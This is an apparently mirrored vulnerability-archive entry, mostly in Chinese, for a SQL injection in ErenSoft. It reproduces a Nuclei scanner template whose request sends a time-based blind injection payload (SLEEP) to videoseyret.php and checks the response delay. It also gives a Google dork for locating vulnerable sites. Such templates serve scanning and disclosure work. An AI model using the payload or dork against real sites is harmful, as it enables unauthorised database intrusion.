---
title: 'erensoft-sqli: ErenSoft - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ErenSoft
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/erensoft-sqli.yaml
biupoc_url: https://poc.biu.life/ti/crOOqx_2QX-1vEcjns2hyb_dmCkSeS7pKkGgoFfhK-fs1uqEg1k32Vu8oc1ibWaGSXFeOU85SvtQRbfV
references:
- https://cxsecurity.com/issue/WLB-2023070055
- https://cxsecurity.com/author/EFETR/1/
- https://cxsecurity.com/dorks/15
- https://app.crowdsec.net/cti/77.90.11.49
- https://www.scribd.com/document/750003702/nykaa
---

# erensoft-sqli: ErenSoft - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/crOOqx_2QX-1vEcjns2hyb_dmCkSeS7pKkGgoFfhK-fs1uqEg1k32Vu8oc1ibWaGSXFeOU85SvtQRbfV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ErenSoft
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SQL Injection is a type of SQL injection attack in which an attacker can exploit a vulnerability in a web application's input fields to manipulate the application's SQL queries.

## PoC

```yaml
id: erensoft-sqli

info:
  name: ErenSoft - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    SQL Injection is a type of SQL injection attack in which an attacker can exploit a vulnerability in a web application's input fields to manipulate the application's SQL queries.
  reference:
    - https://cxsecurity.com/issue/WLB-2023070055
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    google-query: intext:"Kodlama:Erensoft"
  tags: sqli,unauth,erensoft,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /videoseyret.php?id=95%20AND%20(SELECT%204581%20FROM%20(SELECT(SLEEP(6)))NyiX) HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - duration >= 6
          - status_code == 200
          - contains(content_type, "text/html") && contains(body, "videoseyret")
        condition: and

      - type: word
        words:
          - class="entry-title"
# digest: 4a0a00473045022100d2de40f9530fc61891492ce803d6f568cfcf6dffd81fd41b8ada8b118fcc791b02200c302a70e5aaf28f56388745a40c9cb32bc88b8f18066d18e3ba5e705849b44e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_erensoft-sqli-erensoft-sql-injection.yaml`](../../pocs/2025/2025_erensoft-sqli-erensoft-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/erensoft-sqli.yaml
- https://cxsecurity.com/issue/WLB-2023070055
- https://cxsecurity.com/author/EFETR/1/
- https://cxsecurity.com/dorks/15
- https://app.crowdsec.net/cti/77.90.11.49
- https://www.scribd.com/document/750003702/nykaa
